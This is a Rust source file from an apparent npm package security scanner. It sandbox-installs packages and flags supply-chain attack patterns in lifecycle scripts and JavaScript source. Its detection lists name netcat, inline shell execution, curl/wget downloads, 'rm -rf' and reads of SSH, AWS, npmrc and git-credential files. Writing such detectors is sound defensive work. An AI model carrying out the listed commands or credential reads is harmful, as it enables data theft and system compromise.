use anyhow::{anyhow, Result};
use colored::*;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{HashMap, HashSet};
use std::fmt::Write as FmtWrite;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use crate::ast_security_analyzer;

#[derive(Debug, Serialize, Deserialize)]
pub struct PackageAudit {
    pub package_name: String,
    /// Version actually installed in the sandbox (from its package.json).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub version: Option<String>,
    pub has_scripts: bool,
    pub preinstall: Option<String>,
    pub install: Option<String>,
    pub postinstall: Option<String>,
    pub suspicious_patterns: Vec<String>,
    pub source_code_issues: Vec<SourceCodeIssue>,
    pub risk_level: RiskLevel,
    pub dependencies: Vec<String>,
    pub dev_dependencies: Vec<String>,
    pub behavioral_chains: Vec<BehavioralChain>,
    pub risk_score: u32,
}

/// Progress reported by [`SecurityScanner::scan_transitive_with_progress`].
#[derive(Debug)]
pub enum ScanEvent<'a> {
    /// About to scan `package`; `scanned` packages are done so far.
    Scanning {
        package: &'a str,
        depth: usize,
        scanned: usize,
    },
    /// A dependency could not be scanned (the root failing is an error).
    Warning(String),
}

#[derive(Debug, Serialize, Deserialize)]
pub struct TransitiveScanResult {
    pub total_packages: usize,
    pub scanned_packages: usize,
    pub high_risk_count: usize,
    pub medium_risk_count: usize,
    pub packages_with_scripts: usize,
    pub max_depth_reached: usize,
    pub package_audits: HashMap<String, PackageAudit>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SourceCodeIssue {
    pub file_path: String,
    pub line_number: usize,
    pub issue_type: String,
    pub description: String,
    pub severity: IssueSeverity,
    pub code_snippet: Option<String>,
    /// Source lines around `line_number`, captured while the file exists
    /// (sandbox installs replace each other, so it cannot be read later).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub context: Vec<crate::report::ContextLine>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BehavioralChain {
    pub chain_type: AttackChainType,
    pub description: String,
    pub evidence: Vec<String>,
    pub severity: IssueSeverity,
    pub risk_score: u32,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub enum AttackChainType {
    DataExfiltration,
    CredentialTheft,
    RemoteCodeExecution,
    Backdoor,
    Cryptomining,
    Obfuscation,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub enum IssueSeverity {
    Info,
    Warning,
    Critical,
}

/// Ordered from least to most risky, so policies can compare levels.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
pub enum RiskLevel {
    Safe,
    Low,
    Medium,
    High,
    Critical,
}

impl std::str::FromStr for RiskLevel {
    type Err = String;

    fn from_str(s: &str) -> std::result::Result<Self, Self::Err> {
        match s.to_ascii_lowercase().as_str() {
            "safe" | "none" => Ok(RiskLevel::Safe),
            "low" => Ok(RiskLevel::Low),
            "medium" => Ok(RiskLevel::Medium),
            "high" => Ok(RiskLevel::High),
            "critical" => Ok(RiskLevel::Critical),
            other => Err(format!(
                "unknown risk level '{other}' (expected safe, low, medium, high or critical)"
            )),
        }
    }
}

impl RiskLevel {
    /// Lowercase name used in JSON output and on the command line.
    pub fn as_str(&self) -> &'static str {
        match self {
            RiskLevel::Safe => "safe",
            RiskLevel::Low => "low",
            RiskLevel::Medium => "medium",
            RiskLevel::High => "high",
            RiskLevel::Critical => "critical",
        }
    }

    fn color(&self) -> String {
        match self {
            RiskLevel::Safe => "✓ SAFE".green().bold().to_string(),
            RiskLevel::Low => "⚠ LOW".yellow().to_string(),
            RiskLevel::Medium => "⚠ MEDIUM".yellow().bold().to_string(),
            RiskLevel::High => "⚠ HIGH".red().to_string(),
            RiskLevel::Critical => "☠ CRITICAL".red().bold().to_string(),
        }
    }
}

pub struct SecurityScanner {
    temp_dir: PathBuf,
    package_manager: String,
    /// Extra arguments for the sandbox install, e.g. the release-age cutoff,
    /// so the audited version is the same one the real install will pick.
    sandbox_install_args: Vec<String>,
}

/// An audit directory left behind for more than an hour. A directory
/// modified after `now` (another fnpm running at the same moment, or clock
/// skew) is never stale.
fn is_stale_audit(modified: std::time::SystemTime, now: std::time::SystemTime) -> bool {
    now.duration_since(modified)
        .is_ok_and(|age| age > std::time::Duration::from_secs(3600))
}

impl SecurityScanner {
    pub fn new(package_manager: String) -> Result<Self> {
        // Cleanup old audit directories first (older than 1 hour)
        Self::cleanup_old_audits();

        let temp_dir = std::env::temp_dir().join(format!("fnpm-audit-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&temp_dir)?;

        Ok(Self {
            temp_dir,
            package_manager,
            sandbox_install_args: Vec::new(),
        })
    }

    /// Directory the audited packages are installed into.
    pub fn sandbox_dir(&self) -> &Path {
        &self.temp_dir
    }

    /// Pass `args` to every sandbox install (see `sandbox_install_args`).
    pub fn with_sandbox_install_args(mut self, args: Vec<String>) -> Self {
        self.sandbox_install_args = args;
        self
    }

    /// Cleanup old audit directories that weren't properly removed
    fn cleanup_old_audits() {
        let temp_dir = std::env::temp_dir();
        let Ok(entries) = fs::read_dir(&temp_dir) else {
            return;
        };
        let now = std::time::SystemTime::now();
        for entry in entries.flatten() {
            let is_audit = entry
                .file_name()
                .to_str()
                .is_some_and(|name| name.starts_with("fnpm-audit-"));
            if !is_audit {
                continue;
            }
            let modified = entry.metadata().and_then(|m| m.modified());
            if let Ok(modified) = modified {
                if is_stale_audit(modified, now) {
                    let _ = fs::remove_dir_all(entry.path());
                }
            }
        }
    }

    /// Audit a package before installing it
    pub fn audit_package(&self, package: &str) -> Result<PackageAudit> {
        eprintln!("{}", "🔍 Auditing package security...".cyan().bold());

        // Install package in temp directory with --ignore-scripts
        let install_result = self.install_in_sandbox(package);

        // If install fails, cleanup and return error
        if let Err(e) = install_result {
            self.cleanup();
            return Err(e);
        }

        // Find and analyze the package.json
        let package_json_path = match self.find_package_json(package) {
            Ok(path) => path,
            Err(e) => {
                self.cleanup();
                return Err(e);
            }
        };

        let mut audit = match self.analyze_package_json(&package_json_path, package) {
            Ok(audit) => audit,
            Err(e) => {
                self.cleanup();
                return Err(e);
            }
        };

        // Scan JavaScript source code
        eprintln!("{}", "   Scanning source code...".cyan());
        if let Some(package_dir) = package_json_path.parent() {
            self.scan_source_code(package_dir, &mut audit);
        }

        // Recalculate risk level including source code issues and behavioral chains
        self.calculate_and_assign_risk(&mut audit);

        Ok(audit)
    }

    /// Explicitly cleanup temp directory
    fn cleanup(&self) {
        let _ = fs::remove_dir_all(&self.temp_dir);
    }

    fn install_in_sandbox(&self, package: &str) -> Result<()> {
        self.install_in_sandbox_impl(package, true)
    }

    fn install_in_sandbox_quiet(&self, package: &str) -> Result<()> {
        self.install_in_sandbox_impl(package, false)
    }

    fn install_in_sandbox_impl(&self, package: &str, verbose: bool) -> Result<()> {
        if verbose {
            eprintln!("   Installing {} in sandbox...", package.bright_white());
        }

        // Create a minimal package.json in sandbox to prevent npm from looking in parent dirs
        let package_json = self.temp_dir.join("package.json");
        fs::write(
            &package_json,
            r#"{"name":"fnpm-sandbox","version":"1.0.0","private":true}"#,
        )?;

        let (program, base_args): (&str, Vec<&str>) = match self.package_manager.as_str() {
            "npm" => (
                "npm",
                vec!["install", package, "--ignore-scripts", "--no-save"],
            ),
            "pnpm" => ("pnpm", vec!["add", package, "--ignore-scripts"]),
            "yarn" => ("yarn", vec!["add", package, "--ignore-scripts"]),
            "bun" => ("bun", vec!["add", package, "--ignore-scripts"]),
            _ => return Err(anyhow!("Unsupported package manager for audit")),
        };
        let status = Command::new(program)
            .args(&base_args)
            .args(&self.sandbox_install_args)
            .env("FNPM_HOOK_ACTIVE", "1")
            .env("YARN_ENABLE_SCRIPTS", "false")
            .current_dir(&self.temp_dir) // Execute in sandbox directory
            .output()?;

        if !status.status.success() {
            let stderr = String::from_utf8_lossy(&status.stderr);
            return Err(anyhow!("Failed to install package in sandbox: {}", stderr));
        }

        Ok(())
    }

    /// Build the path for an installed package, handling scoped names
    fn package_path(base: &Path, package: &str) -> PathBuf {
        let mut path = base.to_path_buf();
        for segment in package.split('/') {
            path.push(segment);
        }
        path
    }

    /// Try to locate an installed package either at the project root or nested under its parent
    fn resolve_installed_package_path(
        &self,
        root_node_modules: &Path,
        parent_package_dir: Option<&Path>,
        package: &str,
    ) -> Option<PathBuf> {
        let root_candidate = Self::package_path(root_node_modules, package);
        if root_candidate.exists() {
            return Some(root_candidate);
        }

        if let Some(parent_dir) = parent_package_dir {
            let nested = Self::package_path(&parent_dir.join("node_modules"), package);
            if nested.exists() {
                return Some(nested);
            }
        }

        None
    }

    /// Audit a package that is already installed in node_modules (no sandbox install)
    pub fn audit_installed_package(
        &self,
        package_name: &str,
        package_dir: &Path,
    ) -> Result<PackageAudit> {
        let package_json_path = package_dir.join("package.json");
        if !package_json_path.exists() {
            return Err(anyhow!(
                "No package.json found for installed package: {}",
                package_name
            ));
        }

        let mut audit = self.analyze_package_json(&package_json_path, package_name)?;
        self.scan_source_code(package_dir, &mut audit);
        self.calculate_and_assign_risk(&mut audit);

        Ok(audit)
    }

    fn find_package_json(&self, package: &str) -> Result<PathBuf> {
        find_package_json_in(&self.temp_dir.join("node_modules"), package)
    }

    pub fn analyze_package_json(&self, path: &Path, package_name: &str) -> Result<PackageAudit> {
        let content = fs::read_to_string(path)?;
        let json: Value = serde_json::from_str(&content)?;

        let scripts = json.get("scripts");
        // Extract dependencies
        let dependencies = json
            .get("dependencies")
            .and_then(|d| d.as_object())
            .map(|obj| obj.keys().cloned().collect())
            .unwrap_or_default();

        let dev_dependencies = json
            .get("devDependencies")
            .and_then(|d| d.as_object())
            .map(|obj| obj.keys().cloned().collect())
            .unwrap_or_default();

        let mut audit = PackageAudit {
            // `name@1.2.3` names the package `name`: reports, the risk policy
            // and `fnpm allow` exceptions key on the bare name plus `version`.
            package_name: crate::package_manager::split_package_spec(package_name).0,
            version: json
                .get("version")
                .and_then(|v| v.as_str())
                .map(String::from),
            has_scripts: scripts.is_some(),
            preinstall: None,
            install: None,
            postinstall: None,
            suspicious_patterns: Vec::new(),
            source_code_issues: Vec::new(),
            risk_level: RiskLevel::Safe,
            dependencies,
            dev_dependencies,
            behavioral_chains: Vec::new(),
            risk_score: 0,
        };

        if let Some(scripts_obj) = scripts.and_then(|s| s.as_object()) {
            // Extract lifecycle scripts
            let preinstall = scripts_obj
                .get("preinstall")
                .and_then(|v| v.as_str())
                .map(String::from);
            let install = scripts_obj
                .get("install")
                .and_then(|v| v.as_str())
                .map(String::from);
            let postinstall = scripts_obj
                .get("postinstall")
                .and_then(|v| v.as_str())
                .map(String::from);

            audit.preinstall = preinstall.clone();
            audit.install = install.clone();
            audit.postinstall = postinstall.clone();

            // Check for suspicious patterns
            let all_scripts: Vec<String> = vec![
                preinstall.unwrap_or_default(),
                install.unwrap_or_default(),
                postinstall.unwrap_or_default(),
            ];

            for script in &all_scripts {
                self.check_suspicious_patterns(script, &mut audit);
            }

            // Detect behavioral chains from scripts
            self.detect_behavioral_chains(&mut audit);

            // Calculate risk level
            self.calculate_and_assign_risk(&mut audit);
        }

        Ok(audit)
    }

    /// Scan JavaScript source files for malicious patterns
    fn scan_source_code(&self, package_dir: &Path, audit: &mut PackageAudit) {
        self.scan_source_code_files(package_dir, audit);
        self.attach_source_context(audit);
    }

    /// Fill `context` for every finding while its file still exists.
    fn attach_source_context(&self, audit: &mut PackageAudit) {
        let mut cache: HashMap<PathBuf, Vec<String>> = HashMap::new();
        for issue in audit
            .source_code_issues
            .iter_mut()
            .filter(|i| i.context.is_empty())
        {
            let path = Path::new(&issue.file_path);
            let path = if path.is_absolute() {
                path.to_path_buf()
            } else {
                self.temp_dir.join(path)
            };
            let lines = cache.entry(path.clone()).or_insert_with(|| {
                fs::read_to_string(&path)
                    .map(|c| c.lines().map(String::from).collect())
                    .unwrap_or_default()
            });
            issue.context = crate::report::context_from_lines(lines, issue.line_number);
        }
    }

    fn scan_source_code_files(&self, package_dir: &Path, audit: &mut PackageAudit) {
        // Find all JavaScript files
        if let Ok(entries) = self.walk_directory(package_dir) {
            for file_path in entries {
                if let Some(ext) = file_path.extension() {
                    let ext_str = ext.to_str().unwrap_or("");
                    if ext_str == "js"
                        || ext_str == "mjs"
                        || ext_str == "cjs"
                        || ext_str == "ts"
                        || ext_str == "tsx"
                    {
                        self.scan_js_file(&file_path, audit);
                    }
                }
            }
        }
    }

    /// Analyse one JavaScript/TypeScript file.
    ///
    /// - Clean parse: AST findings only (the tree covers the whole file).
    /// - Parser gave up: the program is empty, so the whole regex fallback runs.
    /// - Parser recovered: the AST findings are kept, and the regex fallback
    ///   runs too, because a recovered tree can silently lack code (an invalid
    ///   character at the top level ends the program there). Only the regex
    ///   findings for rules the AST also checks are kept, and only on lines where
    ///   the AST did not already report that rule, so a file that merely has a
    ///   recoverable error does not pick up the noisier regex-only heuristics.
    ///
    /// Both non-clean cases add an `unparseable_source` `Info` finding (no risk
    /// weight) so reports show that the file was only partly understood.
    fn scan_js_file(&self, file_path: &Path, audit: &mut PackageAudit) {
        let Ok(content) = ast_security_analyzer::read_source(file_path) else {
            return;
        };
        let analysis = ast_security_analyzer::analyze_source(
            &content,
            file_path.to_string_lossy().to_string(),
        );

        match analysis.parse {
            ast_security_analyzer::ParseStatus::Clean => {
                audit.source_code_issues.extend(analysis.issues);
            }
            ast_security_analyzer::ParseStatus::Failed(err) => {
                self.add_unparseable_source(file_path, &err, false, audit);
                self.analyze_js_file(file_path, &content, audit);
            }
            ast_security_analyzer::ParseStatus::Recovered(err) => {
                self.add_unparseable_source(file_path, &err, true, audit);
                let covered: HashSet<(usize, &'static str)> = analysis
                    .issues
                    .iter()
                    .filter_map(|i| ast_rule_category(&i.issue_type).map(|c| (i.line_number, c)))
                    .collect();
                let supplement: Vec<SourceCodeIssue> = self
                    .regex_findings(file_path, &content)
                    .into_iter()
                    .filter(|i| match ast_rule_category(&i.issue_type) {
                        Some(category) => !covered.contains(&(i.line_number, category)),
                        None => false,
                    })
                    .collect();
                audit.source_code_issues.extend(analysis.issues);
                audit.source_code_issues.extend(supplement);
            }
        }
    }

    fn add_unparseable_source(
        &self,
        file_path: &Path,
        err: &ast_security_analyzer::ParseError,
        recovered: bool,
        audit: &mut PackageAudit,
    ) {
        let description = if recovered {
            format!(
                "The JavaScript parser recovered from {} syntax error(s) (first: {}); code it skipped was checked with the less precise line-based fallback",
                err.error_count, err.message
            )
        } else {
            format!(
                "The JavaScript parser could not parse this file ({}); it was checked with the less precise line-based fallback",
                err.message
            )
        };
        self.add_source_issue_with_snippet(
            file_path,
            err.line_number,
            "unparseable_source",
            &description,
            IssueSeverity::Info,
            "",
            &mut audit.source_code_issues,
        );
    }

    /// Recursively walk directory to find all files
    fn walk_directory(&self, dir: &Path) -> Result<Vec<PathBuf>> {
        Self::walk_directory_impl(dir)
    }

    fn walk_directory_impl(dir: &Path) -> Result<Vec<PathBuf>> {
        let mut files = Vec::new();

        if dir.is_dir() {
            for entry in fs::read_dir(dir)? {
                let entry = entry?;
                let path = entry.path();

                // Skip node_modules and hidden directories
                if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
                    if name.starts_with('.')
                        || name == "node_modules"
                        || name == "test"
                        || name == "tests"
                    {
                        continue;
                    }
                }

                if path.is_dir() {
                    if let Ok(mut sub_files) = Self::walk_directory_impl(&path) {
                        files.append(&mut sub_files);
                    }
                } else {
                    files.push(path);
                }
            }
        }

        Ok(files)
    }

    /// Analyze a JavaScript file for suspicious patterns
    fn analyze_js_file(&self, file_path: &Path, content: &str, audit: &mut PackageAudit) {
        self.analyze_js_file_impl(file_path, content, audit);
    }

    /// Public method to analyze JS files (exposed for testing)
    #[doc(hidden)]
    pub fn test_analyze_js_file(&self, file_path: &Path, content: &str, audit: &mut PackageAudit) {
        self.analyze_js_file_impl(file_path, content, audit);
    }

    /// Internal implementation of JS file analysis
    fn analyze_js_file_impl(&self, file_path: &Path, content: &str, audit: &mut PackageAudit) {
        let findings = self.regex_findings(file_path, content);
        audit.source_code_issues.extend(findings);

        // After analyzing individual patterns, detect behavioral chains
        self.detect_behavioral_chains(audit);
    }

    /// Line-based fallback for files `oxc` cannot (fully) parse.
    ///
    /// It is less precise than the AST analyzer, so the command-execution rule
    /// follows the AST's model as far as text allows: a call is `Critical` only
    /// when its receiver or callee is bound to `child_process` somewhere in the
    /// file (see [`ChildProcessAliases`]). `.exec()` on anything else, which is
    /// overwhelmingly `RegExp.prototype.exec`, is never reported.
    fn regex_findings(&self, file_path: &Path, content: &str) -> Vec<SourceCodeIssue> {
        let mut issues = Vec::new();
        let aliases = ChildProcessAliases::collect(content);

        for (line_num, line) in content.lines().enumerate() {
            let line_number = line_num + 1;
            // Safely truncate to 100 characters respecting UTF-8 boundaries
            let snippet = if line.chars().count() > 100 {
                let truncated: String = line.chars().take(100).collect();
                format!("{}...", truncated)
            } else {
                line.to_string()
            };

            // Critical patterns. `retrieval(` is not an eval call.
            if fallback_regexes().eval_call.is_match(line) {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "eval() usage",
                    "Executes arbitrary code - high risk for code injection",
                    IssueSeverity::Critical,
                    &snippet,
                    &mut issues,
                );
            }

            // Dynamic function creation - ONLY flag actual new Function() constructor
            // Exclude normal function calls that happen to be named "Function"
            if line.contains("new Function(") {
                // Reduce severity for common legitimate uses
                // TypeScript/Babel compilers often use this for code generation
                let is_likely_malicious = line.contains("atob")
                    || line.contains("base64")
                    || line.contains("eval")
                    || line.contains("Buffer.from");

                let severity = if is_likely_malicious {
                    IssueSeverity::Critical
                } else {
                    // Lower severity for what might be legitimate compilation
                    IssueSeverity::Warning
                };

                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "Dynamic function creation",
                    if is_likely_malicious {
                        "Creates and executes obfuscated code - highly suspicious"
                    } else {
                        "Creates functions dynamically - review if necessary for functionality"
                    },
                    severity,
                    &snippet,
                    &mut issues,
                );
            }

            // Base64 decoding (often used for obfuscation)
            if (line.contains("atob(")
                || line.contains("Buffer.from(") && line.contains("'base64'"))
                && (line.contains("eval") || line.contains("Function"))
            {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "Base64 obfuscated code execution",
                    "Decodes and executes base64 encoded code - highly suspicious",
                    IssueSeverity::Critical,
                    &snippet,
                    &mut issues,
                );
            }

            // Network requests to suspicious domains
            if (line.contains("http://") || line.contains("https://"))
                && (!line.contains("//")
                    || (!line.contains("github.com") && !line.contains("npmjs.org")))
            {
                // Extract potential URL for analysis
                if line.contains("fetch(") || line.contains("axios") || line.contains("request(") {
                    self.add_source_issue_with_snippet(
                        file_path,
                        line_number,
                        "External HTTP request",
                        "Makes HTTP requests to external servers",
                        IssueSeverity::Warning,
                        &snippet,
                        &mut issues,
                    );
                }
            }

            // Loading child_process mirrors the AST's `child_process_import`
            // warning (same rule id), so an unparseable file scores like a
            // parseable one.
            if fallback_regexes().child_process_load.is_match(line) {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "Child process import",
                    "Imports child_process module - can execute system commands",
                    IssueSeverity::Warning,
                    &snippet,
                    &mut issues,
                );
            }

            if let Some((severity, description)) = command_execution_on_line(line, &aliases) {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "System command execution",
                    description,
                    severity,
                    &snippet,
                    &mut issues,
                );
            }

            // File system access to sensitive locations and env vars
            // Only flag process.env if it's being read/transmitted, not just referenced
            let has_sensitive_file_access = line.contains("~/.ssh")
                || line.contains("~/.aws")
                || line.contains("/etc/passwd")
                || line.contains(".npmrc")
                || line.contains(".git-credentials");

            // process.env is only suspicious if being exfiltrated
            let has_env_access = line.contains("process.env")
                && (line.contains("JSON.stringify")
                    || line.contains("fetch")
                    || line.contains("http")
                    || line.contains("POST")
                    || line.contains("send"));

            if has_sensitive_file_access || has_env_access {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "Sensitive file/env access",
                    if has_env_access {
                        "Accesses and potentially transmits environment variables"
                    } else {
                        "Accesses sensitive credential files"
                    },
                    IssueSeverity::Warning,
                    &snippet,
                    &mut issues,
                );
            }

            // Dynamic require
            if line.contains("require(")
                && (line.contains("+") || line.contains("`${") || line.contains("concat"))
            {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "Dynamic module loading",
                    "Dynamically constructs module paths - could load malicious code",
                    IssueSeverity::Warning,
                    &snippet,
                    &mut issues,
                );
            }

            // Obfuscation indicators
            if line.len() > 500 && line.matches("\\x").count() > 10 {
                self.add_source_issue_with_snippet(
                    file_path,
                    line_number,
                    "Heavily obfuscated code",
                    "Contains excessive hex escapes - possible obfuscation",
                    IssueSeverity::Warning,
                    &snippet,
                    &mut issues,
                );
            }
        }

        issues
    }

    /// Detect behavioral attack chains based on pattern combinations
    fn detect_behavioral_chains(&self, audit: &mut PackageAudit) {
        let issues = &audit.source_code_issues;
        let scripts = [
            audit.preinstall.as_deref(),
            audit.install.as_deref(),
            audit.postinstall.as_deref(),
        ];

        // Combine all code for analysis
        let all_code: String = scripts
            .iter()
            .filter_map(|s| *s)
            .collect::<Vec<_>>()
            .join(" ");

        // Pattern 1: Data Exfiltration Chain
        // network + (env OR sensitive files) + (encoding OR obfuscation)
        let has_network = issues.iter().any(|i| i.issue_type.contains("HTTP request"))
            || all_code.contains("fetch")
            || all_code.contains("axios")
            || all_code.contains("http")
            || all_code.contains("curl")
            || all_code.contains("wget");

        let has_sensitive_access = issues
            .iter()
            .any(|i| i.issue_type.contains("Sensitive file/env access"))
            || all_code.contains("process.env")
            || all_code.contains(".ssh")
            || all_code.contains(".aws")
            || all_code.contains(".npmrc");

        let has_encoding = issues
            .iter()
            .any(|i| i.issue_type.contains("base64") || i.issue_type.contains("obfuscated"))
            || all_code.contains("base64")
            || all_code.contains("atob")
            || all_code.contains("btoa");

        if has_network && has_sensitive_access {
            let mut evidence = vec![];
            if has_encoding {
                evidence.push("Uses encoding/obfuscation".to_string());
            }
            evidence.push("Makes network requests".to_string());
            evidence.push("Accesses sensitive data (env vars, credentials)".to_string());

            let severity = if has_encoding {
                IssueSeverity::Critical
            } else {
                IssueSeverity::Warning
            };

            audit.behavioral_chains.push(BehavioralChain {
                chain_type: AttackChainType::DataExfiltration,
                description: "SUPPLY CHAIN ATTACK: Potential data exfiltration detected - accesses sensitive data and makes network requests".to_string(),
                evidence,
                severity,
                risk_score: if has_encoding { 100 } else { 75 },
            });
        }

        // Pattern 2: Credential Theft Chain
        // (ssh OR aws OR npmrc access) + (network OR file write)
        let has_credential_access = all_code.contains(".ssh")
            || all_code.contains(".aws")
            || all_code.contains(".npmrc")
            || all_code.contains(".git-credentials");

        let has_data_transmission = has_network
            || issues.iter().any(|i| i.issue_type.contains("writeFile"))
            || all_code.contains("writeFile");

        if has_credential_access && has_data_transmission {
            audit.behavioral_chains.push(BehavioralChain {
                chain_type: AttackChainType::CredentialTheft,
                description: "SUPPLY CHAIN ATTACK: Credential theft pattern - accesses credential files and can transmit data".to_string(),
                evidence: vec![
                    "Accesses credential files (.ssh, .aws, .npmrc)".to_string(),
                    "Can transmit or write data externally".to_string(),
                ],
                severity: IssueSeverity::Critical,
                risk_score: 95,
            });
        }

        // Pattern 3: Remote Code Execution Chain
        // (download via curl/wget) + (chmod +x OR exec) + eval/Function
        let has_download = all_code.contains("curl")
            || all_code.contains("wget")
            || all_code.contains("git clone");

        let has_execution_prep = all_code.contains("chmod +x") || all_code.contains("chmod 777");

        let has_code_exec = issues
            .iter()
            .any(|i| i.issue_type.contains("eval") || i.issue_type.contains("Dynamic function"))
            || issues
                .iter()
                .any(|i| i.issue_type.contains("System command execution"));

        if has_download && (has_execution_prep || has_code_exec) {
            audit.behavioral_chains.push(BehavioralChain {
                chain_type: AttackChainType::RemoteCodeExecution,
                description: "SUPPLY CHAIN ATTACK: Remote code execution chain - downloads and executes external code".to_string(),
                evidence: vec![
                    "Downloads files from internet".to_string(),
                    "Makes files executable or executes code".to_string(),
                ],
                severity: IssueSeverity::Critical,
                risk_score: 100,
            });
        }

        // Pattern 4: Backdoor Installation
        // network + file write + (persistence indicators like .bashrc, crontab)
        let has_persistence = all_code.contains(".bashrc")
            || all_code.contains(".bash_profile")
            || all_code.contains("crontab")
            || all_code.contains(".config");

        if has_network && has_persistence {
            audit.behavioral_chains.push(BehavioralChain {
                chain_type: AttackChainType::Backdoor,
                description: "SUPPLY CHAIN ATTACK: Backdoor installation pattern - modifies system persistence mechanisms".to_string(),
                evidence: vec![
                    "Network access capability".to_string(),
                    "Modifies shell configs or cron jobs".to_string(),
                ],
                severity: IssueSeverity::Critical,
                risk_score: 90,
            });
        }

        // Pattern 5: Cryptomining indicators
        // CPU-intensive operations + network + background execution
        let has_cpu_intensive = all_code.contains("worker")
            || all_code.contains("crypto")
            || all_code.contains("mining");

        let has_background = all_code.contains("daemon")
            || all_code.contains("nohup")
            || all_code.contains("&")
            || all_code.contains("disown");

        if has_cpu_intensive && has_network && has_background {
            audit.behavioral_chains.push(BehavioralChain {
                chain_type: AttackChainType::Cryptomining,
                description: "SUPPLY CHAIN ATTACK: Potential cryptomining - CPU-intensive background process with network access".to_string(),
                evidence: vec![
                    "CPU-intensive operations".to_string(),
                    "Background/daemon execution".to_string(),
                    "Network connectivity".to_string(),
                ],
                severity: IssueSeverity::Critical,
                risk_score: 85,
            });
        }

        // Pattern 6: Heavy Obfuscation (often indicates malicious intent)
        let obfuscation_count = issues
            .iter()
            .filter(|i| {
                i.issue_type.contains("obfuscated")
                    || i.issue_type.contains("base64")
                    || i.issue_type.contains("hex escape")
            })
            .count();

        let has_eval_with_obfuscation = obfuscation_count > 0
            && issues
                .iter()
                .any(|i| i.issue_type.contains("eval") || i.issue_type.contains("Function"));

        if has_eval_with_obfuscation || obfuscation_count >= 3 {
            audit.behavioral_chains.push(BehavioralChain {
                chain_type: AttackChainType::Obfuscation,
                description: "SUPPLY CHAIN ATTACK: Heavy code obfuscation detected - intentionally hiding malicious behavior".to_string(),
                evidence: vec![
                    format!("{} instances of code obfuscation", obfuscation_count),
                    "Dynamic code execution with obfuscated input".to_string(),
                ],
                severity: IssueSeverity::Critical,
                risk_score: 80,
            });
        }

        dedup_chains(&mut audit.behavioral_chains);
    }

    /// Add a source code issue with code snippet to the audit
    #[allow(clippy::too_many_arguments)]
    fn add_source_issue_with_snippet(
        &self,
        file_path: &Path,
        line_number: usize,
        issue_type: &str,
        description: &str,
        severity: IssueSeverity,
        snippet: &str,
        issues: &mut Vec<SourceCodeIssue>,
    ) {
        let relative_path = file_path
            .strip_prefix(&self.temp_dir)
            .unwrap_or(file_path)
            .to_string_lossy()
            .to_string();

        issues.push(SourceCodeIssue {
            file_path: relative_path,
            line_number,
            issue_type: issue_type.to_string(),
            description: description.to_string(),
            severity,
            code_snippet: if snippet.is_empty() {
                None
            } else {
                Some(snippet.to_string())
            },
            context: Vec::new(),
        });
    }

    fn check_suspicious_patterns(&self, script: &str, audit: &mut PackageAudit) {
        let suspicious = vec![
            ("curl", "Downloads files from internet"),
            ("wget", "Downloads files from internet"),
            ("eval", "Executes arbitrary code"),
            ("chmod +x", "Makes files executable"),
            ("rm -rf", "Destructive file deletion"),
            ("env", "Accesses environment variables"),
            ("process.env", "Accesses environment variables"),
            ("child_process", "Spawns system processes"),
            ("exec", "Executes system commands"),
            ("spawn", "Spawns system processes"),
            ("fs.writeFile", "Writes to filesystem"),
            ("require('http", "HTTP requests"),
            ("require('https", "HTTPS requests"),
            ("fetch(", "Network requests"),
            ("XMLHttpRequest", "Network requests"),
            ("base64", "Obfuscated code"),
            ("/tmp", "Writes to temp directory"),
            ("~/.ssh", "Accesses SSH keys"),
            ("~/.aws", "Accesses AWS credentials"),
            ("/etc/passwd", "Accesses system files"),
            ("ssh-", "SSH operations"),
            ("git clone", "Downloads external code"),
            ("../", "Path traversal - accesses parent directories"),
            ("../../", "Path traversal - accesses parent directories"),
            ("/Users/", "Accesses user home directories"),
            ("/home/", "Accesses user home directories"),
            ("nc ", "Netcat - network connections"),
            ("netcat", "Netcat - network connections"),
            ("python -c", "Executes inline Python code"),
            ("python3 -c", "Executes inline Python code"),
            ("perl -e", "Executes inline Perl code"),
            ("ruby -e", "Executes inline Ruby code"),
            ("php -r", "Executes inline PHP code"),
            ("node -e", "Executes inline Node.js code"),
            ("bash -c", "Executes inline bash commands"),
            ("sh -c", "Executes inline shell commands"),
        ];

        for (pattern, reason) in suspicious {
            if script.contains(pattern) {
                audit
                    .suspicious_patterns
                    .push(format!("{}: {}", pattern, reason));
            }
        }
    }

    fn calculate_risk_level(&self, audit: &PackageAudit) -> RiskLevel {
        // NEW: Calculate risk score based on behavioral chains and individual issues
        let mut risk_score = 0u32;

        // Behavioral chains have the highest weight (supply chain attack indicators)
        for chain in &audit.behavioral_chains {
            risk_score += chain.risk_score;
        }

        // Critical issues from source code
        let critical_source_issues = audit
            .source_code_issues
            .iter()
            .filter(|i| i.severity == IssueSeverity::Critical)
            .count();

        let warning_source_issues = audit
            .source_code_issues
            .iter()
            .filter(|i| i.severity == IssueSeverity::Warning)
            .count();

        // Add points for individual issues (lower weight than behavioral chains)
        risk_score += (critical_source_issues as u32) * 15;
        risk_score += (warning_source_issues as u32) * 5;

        // Add points for suspicious patterns in scripts
        risk_score += (audit.suspicious_patterns.len() as u32) * 8;

        // Scripts presence adds base risk
        if audit.has_scripts {
            let script_count = [&audit.preinstall, &audit.install, &audit.postinstall]
                .iter()
                .filter(|s| s.is_some())
                .count();
            risk_score += (script_count as u32) * 3;
        }

        // Determine risk level based on total score
        // Behavioral chains push score very high (80-100 points each)
        // This ensures supply chain attacks are caught regardless of package popularity
        if risk_score >= 100 {
            RiskLevel::Critical
        } else if risk_score >= 60 {
